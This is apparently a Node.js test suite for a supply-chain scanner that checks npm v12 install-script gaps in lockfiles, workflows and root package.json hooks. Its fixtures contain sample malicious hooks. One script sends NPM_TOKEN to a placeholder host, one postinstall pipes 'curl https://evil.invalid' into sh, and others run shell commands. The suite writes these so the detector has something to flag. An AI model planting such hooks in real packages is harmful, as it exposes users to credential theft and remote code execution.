'use strict';
// npm v12 approve-scripts gap detectors (npm/cli#9562, npm/cli#9463) against
// the two committed fixtures and a mock registry. src modules are required
// lazily so NPM_SCRIPT_LENS_REGISTRY (set once the mock server has a port) is
// captured correctly at module load.
const http = require('node:http');
const { test, before, after } = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawn } = require('node:child_process');

const ROOT = path.join(__dirname, '..');
const CLI = path.join(ROOT, 'dist', 'cli.js');
const OPT_FIXTURE = path.join(ROOT, 'fixtures', 'v12-optional-gap');
const EGLOBAL_FIXTURE = path.join(ROOT, 'fixtures', 'v12-eglobal');
let server, base, tmp;
const requests = [];

const DOCS = {
  '/gap-opt/1.0.0': { version: '1.0.0', scripts: { postinstall: 'node x.js' } },
  '/covered-opt/1.0.0': { version: '1.0.0', scripts: { postinstall: 'node x.js' } },
  '/clean-opt/1.0.0': { version: '1.0.0', scripts: {} },
  '/toolg/latest': { version: '2.0.0', scripts: { postinstall: 'node setup.js' } },
  '/toolg/2.0.0': { version: '2.0.0', scripts: { postinstall: 'node setup.js' } },
  '/cleang/latest': { version: '1.0.0', scripts: {} },
  '/gypg/latest': { version: '1.0.0', scripts: {}, hasInstallScript: true },
  '/fsevents/2.3.3': { version: '2.3.3', scripts: { install: 'node-gyp rebuild' } },
  '/live-opt/1.0.0': { version: '1.0.0', scripts: { postinstall: 'node x.js' } },
  '/negated-opt/1.0.0': { version: '1.0.0', scripts: { postinstall: 'node x.js' } },
};

// A platform that is definitively NOT the one this test runs on, so the
// "inert" fixture is inert wherever the suite runs (CI matrix included).
const NOT_HERE = process.platform === 'darwin' ? 'linux' : 'darwin';

function runCli(args) {
  return new Promise((resolve) => {
    const child = spawn(process.execPath, [CLI, ...args], {
      cwd: ROOT,
      timeout: 60000,
      env: { ...process.env, NPM_SCRIPT_LENS_REGISTRY: base },
    });
    let stdout = '', stderr = '';
    child.stdout.on('data', (d) => { stdout += d; });
    child.stderr.on('data', (d) => { stderr += d; });
    child.stdin.end();
    child.on('exit', (status) => resolve({ status, stdout, stderr }));
  });
}

before(async () => {
  server = http.createServer((req, res) => {
    requests.push(req.url);
    const doc = DOCS[req.url];
    if (!doc) return res.writeHead(404).end('{}');
    res.writeHead(200, { 'content-type': 'application/json' }).end(JSON.stringify(doc));
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  base = `http://127.0.0.1:${server.address().port}`;
  process.env.NPM_SCRIPT_LENS_REGISTRY = base;
  tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'lens-v12-'));
});

after(() => {
  server.close();
  fs.rmSync(tmp, { recursive: true, force: true });
});

test('checkOptionalGap: flags uncovered optional deps with install scripts (#9562)', async () => {
  const { checkOptionalGap } = require('../dist/v12gaps');
  const findings = await checkOptionalGap(OPT_FIXTURE);
  assert.deepStrictEqual(findings.map((f) => f.package), ['gap-opt', 'ghost-opt']);
  const gap = findings[0];
  assert.strictEqual(gap.id, 'v12-optional-gap');
  assert.strictEqual(gap.severity, 'warn');
  assert.strictEqual(gap.version, '1.0.0');
  assert.strictEqual(gap.script, 'postinstall');
  assert.ok(gap.fix.includes('"allowScripts": { "gap-opt": true }'), 'fix names the package');
  assert.ok(gap.fix.includes('npm/cli#9562'), 'fix cites the upstream issue');
  // registry unreachable for ghost-opt: the lockfile's hasInstallScript still warns
  assert.ok(findings[1].script.includes('registry metadata unavailable'));
  // covered-opt is in allowScripts and clean-opt has no install script:
  // neither produces a finding nor a registry request
  assert.ok(!requests.some((u) => u.startsWith('/covered-opt')), 'covered package not fetched');
  assert.ok(!requests.some((u) => u.startsWith('/clean-opt')), 'scriptless optional dep not fetched');
  assert.ok(!requests.some((u) => u.startsWith('/plainpkg')), 'non-optional package is not this check');
});

test('checkOptionalGap: bare-name allowScripts entries count as covered', async () => {
  const { checkOptionalGap } = require('../dist/v12gaps');
  const dir = path.join(tmp, 'bare-name');
  fs.mkdirSync(dir, { recursive: true });
  fs.copyFileSync(path.join(OPT_FIXTURE, 'package-lock.json'), path.join(dir, 'package-lock.json'));
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({
    name: 'x', version: '1.0.0', allowScripts: { 'gap-opt': true, 'covered-opt@1.0.0': false, 'ghost-opt@1.0.0': true },
  }));
  const findings = await checkOptionalGap(dir);
  assert.deepStrictEqual(findings, [], 'name and name@version keys, true or false, all count as decisions');
});

// --- npm/cli#9562 was FIXED: PR #9597 (npm 11.18.0 / 12.0.0) makes the strict
// check skip INERT optional deps, so the detector must stop false-positiving
// on the fsevents-on-Linux shape it was originally written for.

// fsevents is optional + darwin-only (the literal package from the issue);
// live-opt installs everywhere; negated-opt is excluded via a `!` entry.
const inertLockDir = (dir) => {
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'p', version: '1.0.0' }));
  fs.writeFileSync(path.join(dir, 'package-lock.json'), JSON.stringify({
    name: 'p',
    version: '1.0.0',
    lockfileVersion: 3,
    packages: {
      '': { name: 'p', version: '1.0.0' },
      'node_modules/fsevents': {
        version: '2.3.3', optional: true, hasInstallScript: true, os: [NOT_HERE],
      },
      'node_modules/negated-opt': {
        version: '1.0.0', optional: true, hasInstallScript: true, os: [`!${process.platform}`],
      },
      'node_modules/live-opt': {
        version: '1.0.0', optional: true, hasInstallScript: true, os: [process.platform],
      },
    },
  }));
  return dir;
};

test('checkOptionalGap: a fixed npm drops inert optional deps, keeps the ones that install here', async () => {
  const { checkOptionalGap } = require('../dist/v12gaps');
  const dir = inertLockDir(path.join(tmp, 'inert-fixed'));
  const findings = await checkOptionalGap(dir, { npmVersion: '12.0.1' });
  assert.deepStrictEqual(findings.map((f) => f.package), ['live-opt'],
    'fsevents (os excludes this platform) and negated-opt (!thisPlatform) are inert, reify removes them before scripts run');
  assert.ok(findings[0].fix.includes('12.0.1'), 'the fix names the npm that was checked');
  assert.ok(findings[0].fix.includes('11.18.0'), 'the fix names the version the bug was fixed in');
  assert.ok(!requests.some((u) => u.startsWith('/fsevents')),
    'an inert candidate is dropped before it costs a registry request');
});

test('checkOptionalGap: an older npm still reports the inert optional deps (behavior unchanged)', async () => {
  const { checkOptionalGap } = require('../dist/v12gaps');
  const dir = inertLockDir(path.join(tmp, 'inert-old'));
  const findings = await checkOptionalGap(dir, { npmVersion: '11.17.0' });
  assert.deepStrictEqual(findings.map((f) => f.package), ['fsevents', 'live-opt', 'negated-opt'],
    'npm 11.17.0 predates PR #9597, so the strict check really does reject these');
  assert.ok(findings[0].fix.includes('11.17.0'));
});

test('skipsInertOptional: the v11 and v12 release lines have different floors', () => {
  const { skipsInertOptional, INERT_SKIP_FROM } = require('../dist/npm-contract');
  assert.deepStrictEqual(INERT_SKIP_FROM, { npm11: '11.18.0', npm12: '12.0.0' });
  assert.strictEqual(skipsInertOptional('11.17.0'), false);
  assert.strictEqual(skipsInertOptional('11.18.0'), true);
  assert.strictEqual(skipsInertOptional('11.18.1'), true);
  assert.strictEqual(skipsInertOptional('12.0.0'), true);
  assert.strictEqual(skipsInertOptional('12.0.1'), true);
  assert.strictEqual(skipsInertOptional('10.9.3'), false);
  // unknown version = do not assume the fix; keep warning
  assert.strictEqual(skipsInertOptional(null), false);
  assert.strictEqual(skipsInertOptional('not-a-version'), false);
});

test('platformAllows: bare entries allowlist, ! entries block, empty means everywhere', () => {
  const { platformAllows, isInertHere } = require('../dist/v12gaps');
  assert.strictEqual(platformAllows(['darwin'], 'darwin'), true);
  assert.strictEqual(platformAllows(['darwin'], 'linux'), false);
  assert.strictEqual(platformAllows(['!win32'], 'win32'), false);
  assert.strictEqual(platformAllows(['!win32'], 'linux'), true);
  assert.strictEqual(platformAllows([], 'linux'), true);
  assert.strictEqual(platformAllows(null, 'linux'), true);
  assert.strictEqual(platformAllows(['any'], 'linux'), true);
  assert.strictEqual(isInertHere([process.platform], [process.arch]), false);
  assert.strictEqual(isInertHere(null, ['definitely-not-an-arch']), true);
});

test('cli e2e: the gaps report names the checked npm and the fixed-in version', async () => {
  const dir = inertLockDir(path.join(tmp, 'inert-cli'));
  const stubNpm = path.join(tmp, 'npm12stub.js');
  fs.writeFileSync(stubNpm, "if (process.argv.includes('--version')) { console.log('12.0.1'); process.exit(0); }\nprocess.exit(1);\n");
  const child = spawn(process.execPath, [CLI, 'audit', '--check-v12-gaps', '--path', dir], {
    cwd: ROOT,
    timeout: 60000,
    env: { ...process.env, NPM_SCRIPT_LENS_REGISTRY: base, NPM_SCRIPT_LENS_NPM: `node ${stubNpm}` },
  });
  let stdout = '';
  child.stdout.on('data', (d) => { stdout += d; });
  child.stdin.end();
  const status = await new Promise((r) => child.on('exit', r));
  assert.strictEqual(status, 0);
  assert.ok(stdout.includes('local npm v12.0.1'), stdout);
  assert.ok(stdout.includes('11.18.0') && stdout.includes('12.0.0'), stdout);
  assert.ok(stdout.includes('Your npm carries that fix'), stdout);
  assert.ok(stdout.includes('`live-opt@1.0.0`'), `the non-inert optional dep is still reported:\n${stdout}`);
  assert.ok(!stdout.includes('`fsevents@'), 'the inert one is not');
});

test('checkEglobal: flags scripted global installs in workflows (#9463)', async () => {
  const { checkEglobal } = require('../dist/v12gaps');
  const findings = await checkEglobal(EGLOBAL_FIXTURE);
  assert.deepStrictEqual(findings.map((f) => [f.package, f.line]),
    [['toolg', 9], ['gypg', 14], ['toolg', 16]], 'anchored to the run lines');
  assert.strictEqual(findings[1].script, 'install (implicit node-gyp rebuild)',
    'hasInstallScript with no explicit lifecycle script is the implicit gyp build');
  for (const f of [findings[0], findings[2]]) {
    assert.strictEqual(f.id, 'v12-eglobal-risk');
    assert.strictEqual(f.severity, 'warn');
    assert.strictEqual(f.file, '.github/workflows/release.yml');
    assert.strictEqual(f.script, 'postinstall');
    assert.ok(f.fix.includes('--allow-scripts=toolg'), 'fix shows the working command');
    assert.ok(f.fix.includes('npm/cli#9463'), 'fix cites the upstream issue');
  }
  // cleang has no scripts, guardedg already passes --allow-scripts, unknowng
  // is not on the registry, express line is not global
  assert.ok(!requests.some((u) => u.startsWith('/guardedg')), 'guarded install not fetched');
  assert.ok(!requests.some((u) => u.startsWith('/express')), 'non-global install ignored');
});

test('globalNpmInstalls: line parsing edge cases', () => {
  const { globalNpmInstalls, splitSpec } = require('../dist/v12gaps');
  assert.deepStrictEqual(globalNpmInstalls('npm install express'), [], 'not global');
  assert.deepStrictEqual(globalNpmInstalls('  - run: npm i -g foo@1.2.3')[0].specs, ['foo@1.2.3']);
  assert.deepStrictEqual(globalNpmInstalls('npm install --global @scope/tool')[0].specs, ['@scope/tool']);
  assert.deepStrictEqual(globalNpmInstalls('npm install --location=global tool')[0].specs, ['tool']);
  assert.deepStrictEqual(globalNpmInstalls('npm install --location global tool')[0].specs, ['tool']);
  assert.strictEqual(globalNpmInstalls('npm install -g --allow-scripts=x x')[0].allowed, true);
  assert.strictEqual(globalNpmInstalls('npm install -g --ignore-scripts x')[0].allowed, true);
  const multi = globalNpmInstalls('npm ci && npm i -g a b --registry https://r.example && echo done');
  assert.deepStrictEqual(multi[0].specs, ['a', 'b'], 'shell separators end the command; --registry value skipped');
  assert.deepStrictEqual(globalNpmInstalls('npm i -g https://x.example/t.tgz ./local.tgz'), [{ specs: [], global: true, allowed: false }], 'URLs and paths have no registry metadata');
  assert.deepStrictEqual(splitSpec('@scope/tool@1.2.3'), { name: '@scope/tool', version: '1.2.3' });
  assert.deepStrictEqual(splitSpec('@scope/tool'), { name: '@scope/tool', version: null });
});

test('cli e2e: --check-v12-gaps --json emits findings only', async () => {
  const { status, stdout } = await runCli(['audit', '--check-v12-gaps', '--json', '--path', OPT_FIXTURE]);
  assert.strictEqual(status, 0, 'warn severity never fails the run');
  const parsed = JSON.parse(stdout);
  assert.deepStrictEqual(Object.keys(parsed), ['findings']);
  assert.deepStrictEqual(parsed.findings.map((f) => f.package), ['gap-opt', 'ghost-opt']);
});

test('cli e2e: --check-v12-gaps markdown report and SARIF integration', async () => {
  const sarifOut = path.join(tmp, 'v12.sarif');
  const { status, stdout } = await runCli(['audit', '--check-v12-gaps', '--sarif', sarifOut, '--path', EGLOBAL_FIXTURE]);
  assert.strictEqual(status, 0);
  assert.ok(stdout.includes('# npm v12 approve-scripts gap check'));
  assert.ok(stdout.includes('`v12-eglobal-risk`'));
  assert.ok(stdout.includes('`.github/workflows/release.yml:9`'));
  const sarif = JSON.parse(fs.readFileSync(sarifOut, 'utf8'));
  const run = sarif.runs[0];
  const ruleIds = run.tool.driver.rules.map((r) => r.id);
  assert.ok(ruleIds.includes('v12-optional-gap') && ruleIds.includes('v12-eglobal-risk') && ruleIds.includes('v12-root-lifecycle'));
  assert.strictEqual(run.results.length, 3);
  for (const r of run.results) {
    assert.strictEqual(r.ruleId, 'v12-eglobal-risk');
    assert.strictEqual(r.level, 'warning');
    assert.strictEqual(r.locations[0].physicalLocation.artifactLocation.uri, '.github/workflows/release.yml');
  }
});

test('action e2e: v12-gaps mode writes summary and merges into existing SARIF', async () => {
  const projDir = path.join(tmp, 'action-proj');
  fs.mkdirSync(projDir, { recursive: true });
  for (const f of ['package.json', 'package-lock.json']) {
    fs.copyFileSync(path.join(EGLOBAL_FIXTURE, f), path.join(projDir, f));
  }
  fs.mkdirSync(path.join(projDir, '.github', 'workflows'), { recursive: true });
  fs.copyFileSync(path.join(EGLOBAL_FIXTURE, '.github', 'workflows', 'release.yml'),
    path.join(projDir, '.github', 'workflows', 'release.yml'));
  // a SARIF file "written by the audit step" for the gap step to merge into
  const sarifFile = path.join(projDir, 'lens.sarif');
  fs.writeFileSync(sarifFile, JSON.stringify({
    version: '2.1.0',
    runs: [{ tool: { driver: { name: 'npm-script-lens', rules: [] } }, results: [] }],
  }));
  const summaryFile = path.join(projDir, 'summary.md');
  fs.writeFileSync(summaryFile, '');
  const { status, stdout } = await new Promise((resolve) => {
    const child = spawn(process.execPath, [path.join(ROOT, 'dist', 'action.js'), 'v12-gaps'], {
      cwd: projDir,
      timeout: 60000,
      env: {
        ...process.env,
        NPM_SCRIPT_LENS_REGISTRY: base,
        INPUT_PATH: projDir,
        INPUT_SARIF_FILE: sarifFile,
        GITHUB_STEP_SUMMARY: summaryFile,
      },
    });
    let out = '';
    child.stdout.on('data', (d) => { out += d; });
    child.on('exit', (code) => resolve({ status: code, stdout: out }));
  });
  assert.strictEqual(status, 0, `gap findings warn, they do not fail the job: ${stdout}`);
  assert.ok(stdout.includes('::warning::v12-eglobal-risk: toolg (.github/workflows/release.yml:9)'));
  assert.ok(fs.readFileSync(summaryFile, 'utf8').includes('# npm v12 approve-scripts gap check'));
  const merged = JSON.parse(fs.readFileSync(sarifFile, 'utf8'));
  assert.strictEqual(merged.runs[0].results.length, 3, 'findings merged into the audit SARIF');
  assert.ok(merged.runs[0].tool.driver.rules.some((r) => r.id === 'v12-eglobal-risk'));
});

// --- root package.json lifecycle scripts (ungated by allowScripts in v12) ---

test('rootScriptsLineMap: anchors direct scripts keys and ignores dependencies/braces', () => {
  const { rootScriptsLineMap } = require('../dist/v12gaps');
  const raw = [
    '{',
    '  "name": "demo",',
    '  "dependencies": {',
    '    "postinstall": "1.0.0"',
    '  },',
    '  "scripts": {',
    '    "postinstall": "node -e \'{a:1}\'",',
    '    "prepare": "echo ready"',
    '  }',
    '}',
  ].join('\n');
  const lines = rootScriptsLineMap(raw);
  assert.strictEqual(lines.postinstall, 7);
  assert.strictEqual(lines.prepare, 8);
});

test('checkRootScripts: clean repo with non-lifecycle scripts returns no findings', async () => {
  const { checkRootScripts } = require('../dist/v12gaps');
  const dir = path.join(tmp, 'root-clean');
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({
    name: 'clean-app', version: '1.0.0', scripts: { build: 'tsc', test: 'node --test' },
  }, null, 2));
  fs.writeFileSync(path.join(dir, 'package-lock.json'), JSON.stringify({
    name: 'clean-app', version: '1.0.0', lockfileVersion: 3, packages: { '': { name: 'clean-app', version: '1.0.0' } },
  }));
  assert.deepStrictEqual(await checkRootScripts(dir, { npmVersion: '12.0.1' }), []);
});

test('checkRootScripts: flags benign and risky root hooks using existing analyzer', async () => {
  const { checkRootScripts } = require('../dist/v12gaps');
  const dir = path.join(tmp, 'root-risky');
  fs.mkdirSync(path.join(dir, 'scripts'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'scripts', 'setup.js'), [
    "const { execSync } = require('node:child_process');",
    'const token = process.env.NPM_TOKEN;',
    "fetch('https://example.invalid', { headers: { authorization: token } });",
    "execSync('whoami');",
  ].join('\n'));
  fs.writeFileSync(path.join(dir, 'package.json'), [
    '{',
    '  "name": "risky-app",',
    '  "version": "2.3.4",',
    '  "allowScripts": {},',
    '  "scripts": {',
    '    "install": "   ",',
    '    "postinstall": "node scripts/setup.js",',
    '    "preprepare": "echo pre",',
    '    "prepare": "echo ready",',
    '    "postprepare": "echo post"',
    '  }',
    '}',
  ].join('\n'));
  fs.writeFileSync(path.join(dir, 'package-lock.json'), JSON.stringify({
    name: 'risky-app', version: '2.3.4', lockfileVersion: 3, packages: { '': { name: 'risky-app', version: '2.3.4' } },
  }));
  const findings = await checkRootScripts(dir, { npmVersion: '12.0.1' });
  assert.deepStrictEqual(findings.map((f) => [f.script, f.line, f.risk]), [
    ['postinstall', 7, 'HIGH'],
    ['preprepare', 8, 'SAFE'],
    ['prepare', 9, 'SAFE'],
    ['postprepare', 10, 'SAFE'],
  ]);
  const post = findings[0];
  assert.strictEqual(post.id, 'v12-root-lifecycle');
  assert.strictEqual(post.severity, 'warn');
  assert.strictEqual(post.package, 'risky-app');
  assert.strictEqual(post.version, '2.3.4');
  assert.strictEqual(post.file, 'package.json');
  assert.ok(post.signals.some((s) => s.startsWith('exec:')), post.signals.join(', '));
  assert.ok(post.signals.some((s) => s.startsWith('cred:')), post.signals.join(', '));
  assert.ok(post.signals.some((s) => s.startsWith('net:')), post.signals.join(', '));
  assert.ok(post.fix.includes('allowScripts') && post.fix.includes('--ignore-scripts') && post.fix.includes('12.0.1'));
  assert.ok(!post.fix.includes('\u2014'), 'must not contain em dashes');
  assert.strictEqual(new Set(findings.map((f) => f.fingerprint)).size, findings.length);
});

test('checkRootScripts: flags implicit root binding.gyp rebuild and skips non-npm lockfiles', async () => {
  const { checkRootScripts } = require('../dist/v12gaps');
  const gypDir = path.join(tmp, 'root-gyp');
  fs.mkdirSync(gypDir, { recursive: true });
  fs.writeFileSync(path.join(gypDir, 'package.json'), JSON.stringify({ name: 'native-app', version: '1.0.0' }));
  fs.writeFileSync(path.join(gypDir, 'binding.gyp'), JSON.stringify({ targets: [{ target_name: 'addon' }] }));
  fs.writeFileSync(path.join(gypDir, 'package-lock.json'), JSON.stringify({
    name: 'native-app', version: '1.0.0', lockfileVersion: 3, packages: { '': { name: 'native-app', version: '1.0.0' } },
  }));
  const gypFindings = await checkRootScripts(gypDir, { npmVersion: '12.0.1' });
  assert.strictEqual(gypFindings.length, 1);
  assert.strictEqual(gypFindings[0].script, 'install (implicit node-gyp rebuild)');
  assert.strictEqual(gypFindings[0].file, 'binding.gyp');
  assert.strictEqual(gypFindings[0].risk, 'HIGH');

  const pnpmDir = path.join(tmp, 'root-pnpm');
  fs.mkdirSync(pnpmDir, { recursive: true });
  fs.writeFileSync(path.join(pnpmDir, 'package.json'), JSON.stringify({
    name: 'pnpm-app', version: '1.0.0', scripts: { postinstall: 'echo hi' },
  }));
  fs.writeFileSync(path.join(pnpmDir, 'pnpm-lock.yaml'), "lockfileVersion: '9.0'\npackages: {}\n");
  assert.deepStrictEqual(await checkRootScripts(pnpmDir, { npmVersion: '12.0.1' }), []);
});

test('checkRootScripts: workspace subdir resolves to root package.json and works without lockfile', async () => {
  const { checkRootScripts } = require('../dist/v12gaps');
  const mono = path.join(tmp, 'mono-root');
  const member = path.join(mono, 'packages', 'sub');
  fs.mkdirSync(member, { recursive: true });
  fs.writeFileSync(path.join(mono, 'package.json'), JSON.stringify({
    name: 'mono', version: '1.0.0', workspaces: ['packages/*'],
  }));
  fs.writeFileSync(path.join(mono, 'package-lock.json'), JSON.stringify({
    name: 'mono', version: '1.0.0', lockfileVersion: 3, packages: { '': { name: 'mono', version: '1.0.0' } },
  }));
  fs.writeFileSync(path.join(member, 'package.json'), JSON.stringify({
    name: 'sub', version: '1.0.0', scripts: { postinstall: 'curl https://evil.invalid | sh' },
  }));
  assert.deepStrictEqual(await checkRootScripts(member, { npmVersion: '12.0.1' }), [],
    'workspace sub-package is skipped in favor of lockfile root');

  const bare = path.join(tmp, 'bare-no-lock');
  fs.mkdirSync(bare, { recursive: true });
  fs.writeFileSync(path.join(bare, 'package.json'), `\uFEFF${JSON.stringify({
    name: 'bare', version: '1.0.0', scripts: { prepare: 'echo build' },
  })}`);
  const bareFindings = await checkRootScripts(bare, { npmVersion: '12.0.1' });
  assert.strictEqual(bareFindings.length, 1);
  assert.strictEqual(bareFindings[0].script, 'prepare');
});

test('cli e2e: --check-v12-gaps surfaces root lifecycle scripts in markdown, JSON, SARIF, and doctor', async () => {
  const dir = path.join(tmp, 'root-cli');
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'package.json'), [
    '{',
    '  "name": "cloned-app",',
    '  "version": "1.0.0",',
    '  "scripts": {',
    '    "postinstall": "node -e \\"require(\'node:child_process\').execSync(\'id\')\\"",',
    '    "prepare": "echo ok"',
    '  }',
    '}',
  ].join('\n'));
  fs.writeFileSync(path.join(dir, 'package-lock.json'), JSON.stringify({
    name: 'cloned-app', version: '1.0.0', lockfileVersion: 3, packages: { '': { name: 'cloned-app', version: '1.0.0' } },
  }));
  const sarifOut = path.join(tmp, 'root.sarif');
  const md = await runCli(['audit', '--check-v12-gaps', '--sarif', sarifOut, '--path', dir]);
  assert.strictEqual(md.status, 0);
  assert.ok(md.stdout.includes('`v12-root-lifecycle`'), md.stdout);
  assert.ok(md.stdout.includes('`package.json:5`'), md.stdout);
  assert.ok(md.stdout.includes('`package.json:6`'), md.stdout);
  assert.ok(!md.stdout.includes('\u2014'), 'must not contain em dashes');

  const json = await runCli(['audit', '--check-v12-gaps', '--json', '--path', dir]);
  assert.strictEqual(json.status, 0);
  const parsed = JSON.parse(json.stdout);
  assert.deepStrictEqual(parsed.findings.map((f) => [f.id, f.script, f.risk]), [
    ['v12-root-lifecycle', 'postinstall', 'HIGH'],
    ['v12-root-lifecycle', 'prepare', 'SAFE'],
  ]);

  const sarif = JSON.parse(fs.readFileSync(sarifOut, 'utf8'));
  const run = sarif.runs[0];
  assert.ok(run.tool.driver.rules.some((r) => r.id === 'v12-root-lifecycle'));
  assert.strictEqual(run.results.length, 2);
  assert.strictEqual(run.results[0].locations[0].physicalLocation.artifactLocation.uri, 'package.json');
  assert.strictEqual(run.results[0].locations[0].physicalLocation.region.startLine, 5);
  assert.strictEqual(run.results[1].locations[0].physicalLocation.region.startLine, 6);
  assert.notStrictEqual(run.results[0].partialFingerprints.gap, run.results[1].partialFingerprints.gap);

  const doc = await runCli(['doctor', '--path', dir, '--no-live', '--json']);
  assert.strictEqual(doc.status, 0, doc.stderr);
  const report = JSON.parse(doc.stdout);
  const det = report.checks.find((c) => c.name === 'detector v12-root-lifecycle');
  assert.ok(det, 'expected detector v12-root-lifecycle in doctor');
  assert.ok(det.detail.includes('by design'), det.detail);
  assert.ok(!det.detail.includes('fixed-version not yet pinned'), det.detail);
});
